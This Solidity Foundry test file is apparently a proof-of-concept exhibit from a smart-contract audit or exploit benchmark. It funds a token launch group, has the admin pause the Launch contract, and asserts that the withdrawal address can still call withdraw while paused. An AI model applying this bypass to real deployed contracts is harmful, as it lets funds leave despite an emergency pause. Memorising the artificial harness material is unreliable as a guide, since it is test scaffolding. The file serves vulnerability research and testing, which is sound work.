// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_607_L08_r1 is ExhibitHarness {
    bytes32 constant GID = keccak256("g1");
    bytes32 constant PID = keccak256("p1");
    bytes32 constant UID = keccak256("u1");

    function _createGroup() private {
        CurrencyConfig memory cc = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            maxTokenAllocation: 10000e18,
            finalizesAtParticipation: true,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GID, address(currency), cc, s);
    }

    function _fund() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GID,
            launchParticipationId: PID,
            userId: UID,
            userAddress: user1,
            tokenAmount: 1000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000e18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(testWithdrawalAddress);
        _protocol(address(launch));
        _measureToken(address(currency));

        _createGroup();
        _fund();

        // Complete the group so withdraw's status loop passes.
        vm.prank(manager);
        launch.setLaunchGroupStatus(GID, LaunchGroupStatus.COMPLETED);

        // Pause the contract as admin.
        vm.prank(admin.addr);
        launch.pause();

        uint256 amt = launch.getWithdrawableAmountByCurrency(address(currency));
        assertGt(amt, 0, "no withdrawable balance");

        // Claim: withdraw succeeds while paused. Assert the harmful outcome.
        vm.prank(testWithdrawalAddress);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), amt)
        );
        assertTrue(ok, "withdraw blocked while paused (no vulnerability)");
    }
}
